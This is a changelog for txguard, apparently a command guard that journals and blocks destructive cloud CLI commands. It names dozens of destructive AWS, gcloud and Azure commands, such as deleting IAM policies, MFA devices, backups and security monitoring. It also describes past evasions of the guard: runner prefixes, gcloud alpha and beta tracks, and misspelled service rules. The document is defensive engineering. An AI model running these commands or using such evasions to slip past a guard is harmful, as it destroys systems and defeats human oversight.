(uv, poetry, pipenv, pdm, hatch,
rye, conda/mamba/micromamba,
mise, asdf, direnv, pyenv/rbenv/
nodenv/jenv, volta, fnm, nvm,
rustup, bundle/gem/npm/yarn/pnpm
exec) bypassed every rule. The
runner and its run/exec verb are
now stripped during command
normalization, with each
runner's global and verb flags
(`poetry -C app run`,
`pnpm --filter pkg exec`,
`conda run -n base`), positional
skips (`direnv exec <dir>`,
`rustup run <toolchain>`), the
hatch `env:command` form, and
the `npm exec -c 'cmd'` nested
string all handled, so the real
command judges exactly like its
bare form. Install/publish/sync
forms keep their own rules, and
script forms stay allowed:
`uv run -m pytest`, `uv run
--script tool.py args`, `uv run
tool.py`, `npm run build`.
Package runners (npx, uvx, bunx)
are unchanged: their positional
is a package name, not a local
command.

- Corpus: 900/900 attacks blocked
  (26 new), 0/868 benign controls
  (18 new).

## 0.21.161 - 2026-12-20

gcloud release-track bypass,
found by the gcloud/az spelling
audit queued after the AWS pass.
gcloud ships alpha and beta
variants of most commands, and
the denylist keyed on the word
after gcloud, so inserting one
word (`gcloud alpha sql
instances delete`, `gcloud beta
projects delete`) bypassed every
gcloud rule, denylist and egress
alike. The track word is now
stripped during subcommand
normalization, wherever the
global flags sit around it, so
alpha/beta deletes and uploads
judge exactly like their GA
forms while alpha/beta reads and
scoped deletes stay allowed. The
audit also found one dead
spelling: `gcloud kms keys
destroy` does not exist (only
key versions can be destroyed),
so that rule and corpus entry
are replaced by the real
`gcloud kms keys versions
delete`, which was allowed. The
az spellings checked in this
pass (subscription cancel,
front-door waf-policy delete,
security workspace-setting
delete) are all real commands.

- Corpus: 874/874 attacks blocked
  (9 new), 0/850 benign controls
  (5 new).

## 0.21.160 - 2026-12-20

Dead AWS spelling audit. The
fms miss in 0.21.159 suggested
more rules keyed on names the
AWS CLI does not have, so every
aws service and operation name
in the denylist was checked
against the real CLI surface.
Sixteen entries were dead
spellings whose real commands
were allowed: Verified Access
lives under ec2 (both
"verified-access" and
"verifiedaccess" rules were
dead), and sms-voice,
codeguru-profiler, healthomics,
delete-repository-association,
entityresolution delete-workflow,
signer delete-signing-profile,
swf delete-domain, socialmessaging
delete-whatsapp-business-account,
arc-zonal-shift
delete-zonal-autoshift-configuration,
and the Inspector
delete-organization-configuration
added in 0.21.159 (no such
command; turning Inspector off
org-wide is
update-organization-configuration
with an auto-enable value of
false, now covered) all had the
same shape. Each is corrected to
the real command, and Verified
Access trust-provider and
endpoint deletes are newly
covered. Five corpus entries
named commands that do not exist
in any spelling (states
delete-state-machine, account
close-account, purchase-orders
delete-purchase-order, billing
delete-resource-policy, and a
duplicate healthomics reference
store) and are removed rather
than padded, so the corpus
shrinks by three net. Discontinued
services whose names were correct
when they shipped (codestar,
finspace, iotanalytics, qldb,
and similar) stay covered for
older CLIs.

- Corpus: 865/865 attacks blocked
  (2 new, 5 dead removed),
  0/845 benign controls.

## 0.21.159 - 2026-12-20

Security-monitoring teardown
remnants. GuardDuty and Security
Hub disassociation from the
administrator account, disabling
the GuardDuty detector in place
with --no-enable, deleting AWS
Config rules (including the
organization rule), and deleting
the Inspector organization
configuration now trip
infra_destroy, alongside the
detector/trail/recorder deletes
already covered. Scoped forms
stay allowed: deleting one
GuardDuty member, one Security
Hub insight, one Macie
classification job, one Access
Analyzer archive rule, and
re-enabling the detector.

Also fixed a dead rule: the
Firewall Manager policy delete
was keyed on "firewall-manager",
which is not an AWS CLI service
name, so the real command
(aws fms delete-policy) was
allowed. The corpus carried the
same wrong spelling, so it never
caught it; both are corrected.

- Corpus: 868/868 attacks blocked
  (9 new), 0/845 benign controls
  (7 new).

## 0.21.158 - 2026-12-20

CITATION.cff joins the version
surfaces that cannot drift. It still
read 0.13.0 from December 18 while
the package shipped 0.21.157, so
anyone citing txguard, and every
registry that reads the file, got a
version forty-five patch releases
stale. It now matches the package,
and the version-consistency test
checks it alongside pyproject and
this changelog. server.json stays
excluded on purpose: the MCP
registry version must match a
published PyPI package.

- Corpus unchanged: 859/859 attacks
  blocked, 0/838 benign controls
  blocked. Bench unchanged 24/24,
  0/60 benign.
## 0.21.157 - 2026-12-20

`txguard --version` and the doctor
report no longer lie about the build.
`__version__` had drifted to 0.21.106
while releases bumped only pyproject
and the changelog, so every version
surface reported a build fifty
releases old. All three surfaces now
agree, and a regression test ties
`__version__`, the pyproject version,
and the top changelog heading together
so a future bump that misses one fails
CI instead of shipping stale.

- Corpus unchanged: 859/859 attacks
  blocked, 0/838 benign controls
  blocked. Bench unchanged 24/24,
  0/60 benign.
## 0.21.156 - 2026-12-20

The denylist takes a scoped position on
IAM privilege granting. Granting is
escalation but also ordinary, reversible
work, and txguard is a flight recorder,
not a firewall, so scoped grants stay
allowed and journaled: attaching
ReadOnlyAccess, PowerUserAccess, or a
custom policy, adding a user to a group,
creating an access key, and an opaque
file:// policy document whose contents
cannot be verified from the command
line. Only the unambiguous full-admin
forms trip `infra_destroy`: attaching
AdministratorAccess or IAMFullAccess
(full IAM is a direct path to admin) to
a role, user, group, or permission set,
and an inline policy or default policy
version whose literal document grants
every action on every resource. Dry runs
and mentions stay allowed.

- Corpus: 859/859 attacks blocked (8 new),
  0/838 benign controls blocked (11 new).
  Bench unchanged 24/24, 0/60 benign.

## 0.21.155 - 2026-12-20

The denylist covers IAM federation and
trust rewriting: removing an OIDC client
ID, replacing provider thumbprints or
SAML metadata, or deleting a workload
identity provider, its outbound signer,
or its resource policy breaks or repoints
federated sign-in for every workload
behind it; rewriting a role trust policy
changes who may assume the role, and
updating another user's login profile
resets their console password. AWS iam
remove-client-id-from-open-id-connect-provider,
delete-workload-identity-provider,
delete-workload-identity-provider-outbound-signer,
delete-workload-identity-provider-resource-policy,
update-open-id-connect-provider-thumbprint,
update-saml-provider,
update-assume-role-policy, and
update-login-profile all passed with no
hit. They now trip `infra_destroy`,
matched on command position after
global-option stripping. Adding a client
ID, creating a provider, changing your
own password, scoped policy-version and
password policy updates, renames, read
forms, and dry runs stay allowed.

- Corpus: 851/851 attacks blocked (8 new),
  0/827 benign controls blocked (11 new).
  Bench unchanged 24/24, 0/60 benign.

## 0.21.154 - 2026-12-20

The denylist covers IAM authentication and
instance-profile destruction: deleting a
login profile destroys the console password
with no undo, deactivating or deleting an
MFA device strips the second factor, and
removing a role from an instance profile or
deleting the profile cuts every EC2 workload
using it off from its credentials at once.
AWS iam delete-login-profile,
deactivate-mfa-device,
delete-virtual-mfa-device,
delete-instance-profile, and
remove-role-from-instance-profile all passed
with no hit. They now trip `infra_destroy`,
matched on command position after
global-option stripping. Creating a login
profile, enabling MFA, adding a role to a
profile, deleting one scoped credential
(access key, service-specific credential,
server or signing certificate, SSH key),
read forms, and dry runs stay allowed.

- Corpus: 843/843 attacks blocked (5 new),
  0/816 benign controls blocked (12 new).
  Bench unchanged 24/24, 0/60 benign.

## 0.21.153 - 2026-12-20

The denylist covers IAM policy stripping:
detaching a managed policy or deleting an
inline policy from a role or group rewrites
access for every principal or workload
behind it at once, and detaching a deny
policy or deleting a permissions boundary
expands access instead of removing it.
Deleting the account password policy drops
the password rules for every IAM user in the
account. AWS iam detach-role-policy,
delete-role-policy, detach-group-policy,
delete-group-policy,
delete-role-permissions-boundary,
delete-user-permissions-boundary, and
delete-account-password-policy all passed
with no hit. They now trip `infra_destroy`,
matched on command position after
global-option stripping. Attaching or
putting a policy or boundary, deleting one
scoped policy version, account alias, group
membership, or one user's policy (single
identity, like deleting one access key),
read forms, and dry runs stay allowed.

- Corpus: 838/838 attacks blocked (7 new),
  0/804 benign controls blocked (9 new). Bench
  unchanged 24/24, 0/60 benign.

## 0.21.152 - 2026-12-20

The denylist covers Identity Center
permission-set and application policy
stripping: deleting a permission set's
inline policy or permissions boundary, or
detaching a managed or customer managed
policy from it, rewrites access for every
principal and account provisioned from
that set at once, and detaching a deny
policy or dropping the boundary expands
access instead of removing it. Deleting
an application's authentication method,
access scope, or grant breaks the sign-in
path built on it the same way. AWS
sso-admin
delete-inline-policy-from-permission-set,
delete-permissions-boundary-from-permission-set,
detach-managed-policy-from-permission-set,
detach-customer-managed-policy-reference-from-permission-set,
delete-application-authentication-method,
delete-application-access-scope, and
delete-application-grant all passed with
no hit. They now trip `infra_destroy`,
matched on command position after
global-option stripping. Attaching or
putting a policy or boundary,
provisioning, deleting one scoped
application assignment or group
membership (ordinary offboarding,
reversible by recreating it), read forms,
and dry runs stay allowed.

- Corpus: 831/831 attacks blocked (7 new),
  0/795 benign controls blocked (8 new). Bench
  unchanged 24/24, 0/60 benign.

## 0.21.151 - 2026-12-20

The denylist covers organization policy and
IAM Identity Center remnants: detaching or
deleting an organization policy, disabling a
policy type, or deleting the organization
resource policy removes a guardrail from
every account under the target at once, and
deleting a permission set, an Identity
Center application, or a trusted token
issuer destroys the access path built on it.
AWS organizations delete-policy,
detach-policy, disable-policy-type, and
delete-resource-policy, and sso-admin
delete-permission-set, delete-application,
and delete-trusted-token-issuer all passed
with no hit. They now trip `infra_destroy`,
matched on command position after
global-option stripping. Attaching a policy,
enabling a policy type, creating a
permission set, deleting one scoped account
assignment (ordinary offboarding, reversible
by recreating it), read forms, and dry runs
stay allowed. There is no
update-organization command and no
feature-set downgrade to block: enabling
all features is one-way.

- Corpus: 824/824 attacks blocked (8 new),
  0/787 benign controls blocked (7 new). Bench
  unchanged 24/24, 0/60 benign.

## 0.21.150 - 2026-12-20

The denylist covers organization and identity
remnants: deregistering a delegated
administrator or disabling trusted access
severs a security service integration for
every member account at once, deleting the
IAM Identity Center ABAC configuration
deletes all of its attribute mappings, and
overwriting primary or alternate contact
information redirects account recovery and
billing notices. AWS organizations
deregister-delegated-administrator and
disable-aws-service-access, sso-admin
delete-instance-access-control-attribute-
configuration, and account
put-contact-information and
put-alternate-contact all passed with no hit.
They now trip `infra_destroy`, matched on
command position after global-option
stripping. Enabling trusted access,
registering a delegated administrator,
creating the ABAC configuration, read forms,
and dry runs stay allowed.

- Corpus: 816/816 attacks blocked (6 new),
  0/780 benign controls blocked (7 new). Bench
  unchanged 24/24, 0/60 benign.

## 0.21.149 - 2026-12-20

The denylist covers account identity
remnants: disabling a Region removes all IAM
access to resources in it and destroys IAM
resources there, starting or accepting a
primary email update changes the root user
email the account is recovered through, and
disassociating a private pricing contract
drops the negotiated rates the account is
billed under. AWS account disable-region,
start-primary-email-update, and
accept-primary-email-update, and billing
disassociate-contract all passed with no hit.
They now trip `infra_destroy`, matched on
command position after global-option
stripping. Scoped and reversible forms stay
allowed: enabling a Region, associating a
contract, opting out of Cost Optimization Hub
recommendations, read forms, and dry runs. A
queued form that does not exist in the CLI,
account delete-primary-email-update, was
dropped rather than padded in.

- Corpus: 810/810 attacks blocked (5 new),
  0/773 benign controls blocked (6 new). Bench
  unchanged 24/24, 0/60 benign.

## 0.21.148 - 2026-12-20

The denylist covers billing guardrail
remnants: the budget notification (deleting it
also deletes its subscribers) and budget action
that warn on or act against overspend, the
procurement portal preference e-invoices are
delivered through, the account alternate
contact for billing, operations, or security,
and the resource policy sharing a Marketplace
entity or billing view. AWS budgets
delete-notification and delete-budget-action,
invoicing delete-procurement-portal-preference,
account delete-alternate-contact,
marketplace-catalog delete-resource-policy,
and billing delete-resource-policy all passed
with no hit. They now trip `infra_destroy`,
matched on command position after
global-option stripping. Scoped forms stay
allowed: deleting one budget subscriber, read
forms, and dry runs. Queued forms that do not
exist in the CLI were dropped rather than
padded in: freetier, Cost Explorer scheduled
report and notification subscription, billing
preference, Partner Central selling system
settings, and Cost Optimization Hub enrollment
deletion.

- Corpus: 805/805 attacks blocked (7 new),
  0/767 benign controls blocked (6 new). Bench
  unchanged 24/24, 0/60 benign.

## 0.21.147 - 2026-12-20

The denylist covers tax, billing-view, and
pricing remnants: the tax registration invoices
are issued under, the billing view cost access
is scoped by (force deletion breaks derived
views and budgets), the Billing Conductor
pricing plan, pricing rule, and custom line
item pro forma bills are computed from, and the
Partner Central resource snapshot job. AWS
taxsettings delete-tax-registration,
batch-delete-tax-registration, and
delete-supplemental-tax-registration, billing
delete-billing-view, billingconductor
delete-custom-line-item, delete-pricing-plan,
and delete-pricing-rule, and
partnercentral-selling
delete-resource-snapshot-job all passed with no
hit. They now trip `infra_destroy`, matched on
command position after global-option stripping.
Scoped forms stay allowed: read forms, stopping
a snapshot job, cancelling an open Marketplace
change set, and dry runs.

- Corpus: 798/798 attacks blocked (9 new),
  0/761 benign controls blocked (9 new). Bench
  unchanged 24/24, 0/60 benign.

## 0.21.146 - 2026-12-20

The denylist covers cost-category and
pricing-calculator remnants: the cost category
definition expenses are categorized by, and the
saved bill estimate, bill scenario, and workload
estimate finance modeled spend in. Deleting the
definition stops categorization from this month
forward; deleting a saved estimate drops the
modeled numbers other clients read, with no undo
on the far side. AWS ce
delete-cost-category-definition and
bcm-pricing-calculator delete-bill-estimate,
delete-bill-scenario, and
delete-workload-estimate all passed with no hit.
They now trip `infra_destroy`, matched on command
position after global-option stripping. Scoped
forms stay allowed: read forms and dry runs.

- Corpus: 789/789 attacks blocked (5 new), 0/752
  benign controls blocked (5 new). Bench unchanged
  24/24, 0/60 benign.

## 0.21.145 - 2026-12-20

The denylist covers billing and cost-management
remnants: the billing group charges are grouped
by, the budget alerting on spend, the cost anomaly
monitor and subscription watching for spikes, the
cost and usage report definition finance reads,
the invoice unit invoices are issued to, the
billing data export feeding reporting, and the
purchase order procurement tracks against.
Deleting the container drops the configured
billing guardrail other clients depend on, with
no undo on the far side. AWS billingconductor
delete-billing-group, budgets delete-budget, ce
delete-anomaly-monitor and
delete-anomaly-subscription, cur
delete-report-definition, invoicing
delete-invoice-unit, bcm-data-exports
delete-export, and purchase-orders
delete-purchase-order all passed with no hit.
They now trip `infra_destroy`, matched on command
position after global-option stripping. Scoped
forms stay allowed: read forms and dry runs.

- Corpus: 784/784 attacks blocked (9 new), 0/747
  benign controls blocked (9 new). Bench unchanged
  24/24, 0/60 benign.

## 0.21.144 - 2026-12-20

The denylist covers Signer, Route 53 Resolver, IoT
security, Greengrass, Entity Resolution, and B2B
Data Interchange remnants: the signing profile
releases are signed with, the resolver endpoint
hybrid DNS depends on, the IoT authorizer, Device
Defender dimension, mitigation action, or scheduled
audit guarding the fleet, the Greengrass deployment
pushed to edge devices, the ID mapping workflow
joining identity records, and the B2BI partnership
trading partners exchange through. Deleting the
container drops the configured service other
clients depend on, with no undo on the far side.
AWS signer delete-signing-profile, route53resolver
delete-resolver-endpoint, iot delete-authorizer,
delete-dimension, delete-mitigation-action, and
delete-scheduled-audit, greengrassv2
delete-deployment, entityresolution
delete-id-mapping-workflow, and b2bi
delete-partnership all passed with no hit. They now
trip `infra_destroy`, matched on command position
after global-option stripping. Scoped forms stay
allowed: read forms and dry runs.

- Corpus: 775/775 attacks blocked (10 new), 0/738
  benign controls blocked (10 new). Bench unchanged
  24/24, 0/60 benign.

## 0.21.143 - 2026-12-20

The denylist covers IoT, FleetWise, Greengrass,
Timestream, Entity Resolution, DataZone, ARC zonal
shift, and B2B Data Interchange remnants: the IoT
billing group or job template the fleet runs on, the
FleetWise fleet or campaign collecting vehicle data,
the Greengrass component deployed to edge devices,
the Timestream scheduled query materializing
reports, the Entity Resolution workflow or schema
mapping matching records, the DataZone project
holding governed assets, the zonal autoshift
configuration protecting a load balancer, and the
B2BI transformer or profile trading partners depend
on. Deleting the container drops the configured
service other clients depend on, with no undo on the
far side. AWS iot delete-billing-group and
delete-job-template, iotfleetwise delete-fleet and
delete-campaign, greengrassv2 delete-component,
timestream-query delete-scheduled-query,
entityresolution delete-workflow and
delete-schema-mapping, datazone delete-project,
arc-zonal-shift delete-zonal-autoshift-configuration,
and b2bi delete-transformer and delete-profile all
passed with no hit. They now trip `infra_destroy`,
matched on command position after global-option
stripping. Scoped forms stay allowed: one IoT
certificate, one FleetWise vehicle, read forms, and
dry runs.

- Corpus: 765/765 attacks blocked (13 new), 0/728
  benign controls blocked (12 new). Bench unchanged
  24/24, 0/60 benign.

## 0.21.142 - 2026-12-20

The denylist covers AppSync, IoT Analytics, IoT
SiteWise, and Personalize remnants: the GraphQL API
clients call, the IoT Analytics dataset, channel, or
datastore holding the ingested history, the SiteWise
asset or project modeling the plant, and the
Personalize campaign serving recommendations.
Deleting the container drops the configured service
other clients depend on, with no undo on the far
side. AWS appsync delete-graphql-api, iotanalytics
delete-dataset, delete-channel, and delete-datastore,
iotsitewise delete-asset and delete-project, and
personalize delete-campaign all passed with no hit.
They now trip `infra_destroy`, matched on command
position after global-option stripping. Scoped forms
stay allowed: one AppSync API key, read forms, and
dry runs.

- Corpus: 752/752 attacks blocked (8 new), 0/716 benign
  controls blocked (10 new). Bench unchanged 24/24, 0/60
  benign.

## 0.21.141 - 2026-12-20

The denylist covers messaging, GameLift, Deadline,
and HealthOmics remnants: the Pinpoint email or
SMS/voice configuration set other senders route
through, the WhatsApp business account itself,
GameLift build, script, alias, matchmaking
configuration, or game session queue, Deadline farm
or queue, and HealthOmics workflow or reference
store. Deleting the container drops the configured
service other clients depend on, with no undo on the
far side. AWS pinpoint-email,
pinpoint-sms-voice-v2, and sms-voice
delete-configuration-set, socialmessaging
delete-whatsapp-business-account, gamelift
delete-build, delete-script, delete-alias,
delete-matchmaking-configuration, and
delete-game-session-queue, deadline delete-farm and
delete-queue, and healthomics delete-workflow and
delete-reference-store all passed with no hit. They
now trip `infra_destroy`, matched on command position
after global-option stripping. Scoped forms stay
allowed: one Deadline job, one HealthOmics run, read
forms, and dry runs.

- Corpus: 744/744 attacks blocked (14 new), 0/706 benign
  controls blocked (12 new). Bench unchanged 24/24, 0/60
  benign.

## 0.21.140 - 2026-12-20

The denylist covers Chime, AppStream, and WorkSpaces
remnants: the Chime SDK messaging channel or channel
flow, Chime SDK identity app instance, SIP rule routing
calls into a voice connector, AppStream directory
config, app block or its builder, or fleet image, and
the WorkSpaces bundle or connection alias itself.
Deleting the container drops the configured service
other clients depend on, with no undo on the far side:
a channel takes its message history, an app instance
takes every user and endpoint under it. AWS
chime-sdk-messaging delete-channel and
delete-channel-flow, chime-sdk-identity
delete-app-instance, chime-sdk-voice delete-sip-rule,
appstream delete-directory-config,
delete-app-block-builder, delete-app-block, and
delete-image, and workspaces delete-workspace-bundle
and delete-connection-alias all passed with no hit.
They now trip `infra_destroy`, matched on command
position after global-option stripping. Scoped forms
stay allowed: one app instance user, one entitlement
in a surviving stack, one email identity or template,
one meeting, read forms, and dry runs.

- Corpus: 730/730 attacks blocked (11 new), 0/694 benign
  controls blocked (12 new). Bench unchanged 24/24, 0/60
  benign.

## 0.21.139 - 2026-12-20

The denylist covers workplace and contact remnants:
the SES v2 configuration set, contact list, or
dedicated IP pool, AppStream fleet, stack, or image
builder, Chime SDK Voice SIP media application, voice
profile domain, voice connector, or connector group,
Connect outbound campaign or its instance config,
Amazon Q App, WorkSpaces pool, or WorkSpaces IP access
control group itself. Deleting the container drops the
configured service other clients depend on, with no
undo on the far side: a contact list takes every
contact on it, a voice profile domain takes every
enrolled voice print. AWS sesv2
delete-configuration-set, delete-contact-list, and
delete-dedicated-ip-pool, appstream delete-fleet,
delete-stack, and delete-image-builder, chime-sdk-voice
delete-sip-media-application,
delete-voice-profile-domain, delete-voice-connector,
and delete-voice-connector-group, connectcampaigns
delete-campaign and delete-connect-instance-config,
qapps delete-q-app, and workspaces
terminate-workspaces-pool and delete-ip-group all
passed with no hit. They now trip `infra_destroy`,
matched on command position after global-option
stripping. Scoped forms stay allowed: one contact in a
surviving list, one event destination, one AppStream
user, one phone number, one voice profile in a
surviving domain, read forms, and dry runs.

- Corpus: 719/719 attacks blocked (16 new), 0/682 benign
  controls blocked (14 new). Bench unchanged 24/24, 0/60
  benign.

## 0.21.138 - 2026-12-20

The denylist covers media, location, and IoT remnants:
the MediaTailor playback configuration, channel, or
source location, Location Service map, tracker,
geofence collection, route calculator, or place index,
IVS chat room, IoT Events detector model or input, IoT
TwinMaker workspace, GameLift Streams stream group, or
Ground Station mission profile or dataflow endpoint
group itself. Deleting the container drops the
configured service other clients depend on, with no
undo on the far side. AWS mediatailor
delete-playback-configuration, delete-channel, and
delete-source-location, location delete-map,
delete-tracker, delete-geofence-collection,
delete-route-calculator, and delete-place-index,
ivschat delete-room, iotevents delete-detector-model
and delete-input, iottwinmaker delete-workspace,
gameliftstreams delete-stream-group, and groundstation
delete-mission-profile and
delete-dataflow-endpoint-group all passed with no hit.
They now trip `infra_destroy`, matched on command
position after global-option stripping. Scoped forms
stay allowed: one geofence in a surviving collection,
one program in a surviving MediaTailor channel, one
chat message, read forms, and dry runs.

- Corpus: 703/703 attacks blocked (16 new), 0/668 benign
  controls blocked (14 new). Bench unchanged 24/24, 0/60
  benign.

## 0.21.137 - 2026-12-20

The denylist covers language and document AI remnants:
the Translate terminology or parallel-data corpus,
Transcribe vocabulary, vocabulary filter, or custom
language model, Polly lexicon, Textract adapter,
Comprehend entity recognizer or flywheel, or Bedrock
flow itself. Deleting the container drops the trained
model or curated language asset other jobs depend on,
with no undo on the far side. AWS translate
delete-terminology and delete-parallel-data, transcribe
delete-vocabulary, delete-vocabulary-filter, and
delete-language-model, polly delete-lexicon, textract
delete-adapter, comprehend delete-entity-recognizer and
delete-flywheel, and bedrock-agent delete-flow all passed
with no hit. They now trip `infra_destroy`, matched on
command position after global-option stripping. Scoped
forms stay allowed: one FAQ in a surviving Kendra index,
one Lex bot alias, one adapter version, one transcription
job, read forms, and dry runs.

- Corpus: 687/687 attacks blocked (11 new), 0/654 benign
  controls blocked (13 new). Bench unchanged 24/24, 0/60
  benign.

## 0.21.136 - 2026-12-20

The denylist covers dev-tools, Lookout, and ML remnants:
the CodeGuru repository association or profiling group,
Lookout anomaly detector, equipment dataset or model,
vision project, Fraud Detector detector or model, Inspector
assessment target, Personalize solution, Forecast
predictor, Rekognition project, or Comprehend endpoint
itself. Deleting the container drops the trained model,
detector history, or review coverage with no undo on the
far side. AWS codeguru-reviewer
delete-repository-association, codeguru-profiler
delete-profiling-group, lookoutmetrics
delete-anomaly-detector, lookoutequipment delete-dataset
and delete-model, lookoutvision delete-project,
frauddetector delete-detector and delete-model, inspector
delete-assessment-target, personalize delete-solution,
forecast delete-predictor, rekognition delete-project, and
comprehend delete-endpoint all passed with no hit. They now
trip `infra_destroy`, matched on command position after
global-option stripping. Scoped forms stay allowed: one
alert in a surviving detector, one model version in a
surviving vision project, read forms, and dry runs.

- Corpus: 676/676 attacks blocked (14 new), 0/641 benign
  controls blocked (14 new). Bench unchanged 24/24, 0/60
  benign.

## 0.21.135 - 2026-12-20

The denylist covers governance and control-plane remnants:
the AppConfig application, Verified Access instance, VPC
Lattice service network, global network, Control Tower
landing zone, Service Catalog portfolio, Proton environment,
CodeStar project, Audit Manager assessment, RAM resource
share, license configuration, or IAM Identity Center
instance itself. Deleting the container tears down the
governance or sharing structure other accounts and teams
hang off, with no undo on the far side. AWS appconfig
delete-application, verifiedaccess
delete-verified-access-instance, vpc-lattice
delete-service-network, networkmanager
delete-global-network, controltower delete-landing-zone,
servicecatalog delete-portfolio, proton delete-environment,
codestar delete-project, auditmanager delete-assessment, ram
delete-resource-share, license-manager
delete-license-configuration, and sso-admin delete-instance
all passed with no hit. They now trip `infra_destroy`,
matched on command position after global-option stripping.
Scoped forms stay allowed: one configuration profile in a
surviving application, read forms, and dry runs.

- Corpus: 662/662 attacks blocked (13 new), 0/627 benign
  controls blocked (14 new). Bench unchanged 24/24, 0/60
  benign.

## 0.21.134 - 2026-12-20

The denylist covers specialty data-store remnants: the FHIR,
imaging, genomics, supply-chain, finance, search, knowledge,
data-exchange, or clean-room store itself, the Spanner
database, AlloyDB cluster, Memorystore instance, or
healthcare dataset, and the Azure SQL database or Recovery
Services vault. These hold the records, not a copy of them,
and deleting the store takes its contents with no undo on
the far side. AWS healthlake delete-fhir-datastore,
medical-imaging delete-datastore, omics
delete-reference-store/delete-sequence-store, supplychain
delete-instance, finspace delete-environment, cloudsearch
delete-domain, opensearchserverless delete-collection,
kendra delete-index, qbusiness delete-application,
dataexchange delete-data-set, and cleanrooms
delete-collaboration, gcloud spanner databases delete,
alloydb clusters delete, memorystore instances delete, and
healthcare datasets delete, and Azure sql db delete and
recoveryservices vault delete all passed with no hit. They
now trip `infra_destroy`, matched on command position after
global-option stripping. Scoped forms stay allowed: one data
source in a surviving index, read forms, and dry runs.

- Corpus: 649/649 attacks blocked (21 new), 0/613 benign
  controls blocked (21 new). Bench unchanged 24/24, 0/60
  benign.

## 0.21.133 - 2026-12-20

The denylist covers observability and data-plane remnants:
the app monitor, Grafana workspace, cross-account sink,
monitored application, resilience app, data pipeline, or
data domain itself, and the Azure Grafana workspace or data
collection rule/endpoint feeding it. Deleting the monitor
stops collection, and deleting the container takes its
definition and history with no undo on the far side. AWS rum
delete-app-monitor, grafana delete-workspace, oam
delete-sink, application-insights delete-application,
resiliencehub delete-app, datapipeline delete-pipeline, and
datazone delete-domain, and Azure grafana delete and monitor
data-collection rule/endpoint delete all passed with no hit.
They now trip `infra_destroy`, matched on command position
after global-option stripping. Scoped forms stay allowed:
one canary, one trace group whose members survive, one chaos
experiment template, read forms, and dry runs.

- Corpus: 628/628 attacks blocked (12 new), 0/592 benign
  controls blocked (12 new). Bench unchanged 24/24, 0/60
  benign.

## 0.21.132 - 2026-12-20

The denylist covers comms and workplace destruction: the
contact center, engagement app, email configuration set,
meeting account, app service, workflow domain, mail
organization, web portal, voice domain, assistant, dialog
agent, comms or maps account, hosting plan, static site, or
Spring app itself, where every flow, queue, identity, or
deployment under it is gone with no undo on the far side.
AWS connect delete-instance, pinpoint delete-app, ses
delete-configuration-set, chime delete-account, apprunner
delete-service, swf delete-domain, workmail
delete-organization, workspaces-web delete-portal, voice-id
delete-domain, and wisdom delete-assistant, gcloud dialogflow
cx agents delete, and Azure communication, maps account,
appservice plan, staticwebapp, and spring delete all passed
with no hit. They now trip `infra_destroy`, matched on
command position after global-option stripping. Scoped forms
stay allowed: one contact flow or email identity in a
surviving instance, one terminated workspace, read forms, and
dry runs.

- Corpus: 616/616 attacks blocked (19 new), 0/580 benign
  controls blocked (19 new). 492 tests, bench unchanged
  24/24, 0/60 benign.

## 0.21.131 - 2026-12-20

The denylist covers IoT, media, and integration destruction:
the thing, rule, portal, channel, flow, ETL job, transfer
server, fleet, batch queue, or state machine itself, where
every device, stream, or scheduled run under it is gone with
no undo on the far side. AWS iot delete-thing,
delete-thing-group, delete-thing-type, delete-topic-rule, and
delete-policy, iotsitewise delete-portal, iotevents
delete-detector-model, iotanalytics delete-pipeline,
greengrassv2 delete-core-device, mediaconvert delete-queue,
medialive, mediapackage, and ivs delete-channel, mediaconnect
and appflow delete-flow, mediastore delete-container,
kinesisvideo delete-stream, glue delete-job and
delete-workflow, datasync delete-task, transfer delete-server,
gamelift delete-fleet, batch delete-compute-environment and
delete-job-queue, and states delete-state-machine, gcloud
data-fusion instances delete, and Azure iot hub, iot dps, iot
central app, logic workflow, and logic integration-account
delete all passed with no hit. They now trip `infra_destroy`,
matched on command position after global-option stripping.
Scoped forms stay allowed: one device certificate, one Glue
table or trigger, one DataSync location, one Transfer user,
one media input, read forms, and dry runs.

- Corpus: 597/597 attacks blocked (34 new), 0/561 benign
  controls blocked (32 new). 492 tests, bench unchanged
  24/24, 0/60 benign.

## 0.21.130 - 2026-12-20

The denylist covers the AI/ML remnants beyond the SageMaker
endpoint and domain and the Vertex endpoint and model: the
agent, guardrail, knowledge base, model, notebook, feature
group, dataset group, collection, classifier, or bot itself,
and the dataset, index, or ML workspace holding it, where
the trained or configured artifact is gone with no undo on
the far side. AWS bedrock-agent delete-agent and
delete-knowledge-base, bedrock delete-guardrail, sagemaker
delete-model, delete-notebook-instance, delete-feature-group,
delete-project, delete-pipeline, and
delete-model-package-group, forecast and personalize
delete-dataset-group, rekognition delete-collection,
comprehend delete-document-classifier, and lexv2-models
delete-bot, gcloud ai datasets, feature-groups,
index-endpoints, and indexes delete and notebooks and
workbench instances delete, and Azure cognitiveservices
account, ml workspace, ml online-endpoint, ml
batch-endpoint, and bot delete all passed with no hit. They
now trip `infra_destroy`, matched on command position after
global-option stripping. Scoped forms stay allowed: one
data source, user profile, or space inside a surviving
knowledge base or domain, one custom job, one model version,
read forms, and dry runs.

- Corpus: 563/563 attacks blocked (28 new), 0/529 benign
  controls blocked (28 new). 492 tests, bench unchanged
  24/24, 0/60 benign.

## 0.21.129 - 2026-12-20

The denylist covers the backup and recovery remnants:
the plan or lifecycle policy that makes future recovery
points, a recovery point, database or filesystem backup,
or machine image itself, and the archive or backup vault,
where the undo path is gone with no copy on the far side.
AWS backup delete-backup-plan and delete-recovery-point,
dlm delete-lifecycle-policy, fsx delete-backup, rds
delete-db-snapshot and delete-db-cluster-snapshot, and
glacier delete-vault, gcloud compute images and
machine-images delete, backup-dr backup-vaults delete,
and sql backups delete, and Azure backup vault,
dataprotection backup-vault, and image delete all passed
with no hit. They now trip `infra_destroy`, matched on
command position after global-option stripping. Scoped
forms stay allowed: one archive, one backup selection
inside a surviving plan, deregistering an image whose
snapshot remains, one gallery image version, read forms,
and dry runs.

- Corpus: 535/535 attacks blocked (17 new), 0/501 benign
  controls blocked (17 new). 492 tests, bench unchanged
  24/24, 0/60 benign.

## 0.21.128 - 2026-12-20

The denylist covers the remaining whole-identity forms:
the group, customer-managed policy, custom role, workforce
pool, policy store, or managed identity itself, where every
principal or workload depending on it stops working with no
undo on the far side. AWS iam delete-group and delete-policy,
identitystore delete-user and delete-group, and
verifiedpermissions delete-policy-store, gcloud identity
groups delete, iam roles delete, and iam workforce-pools
delete, and Azure identity delete and role definition
delete all passed with no hit. They now trip
`infra_destroy`, matched on command position after
global-option stripping. Scoped credential rotation stays
allowed: deleting one access key, service-account key, or
app credential, one role assignment, one federation provider
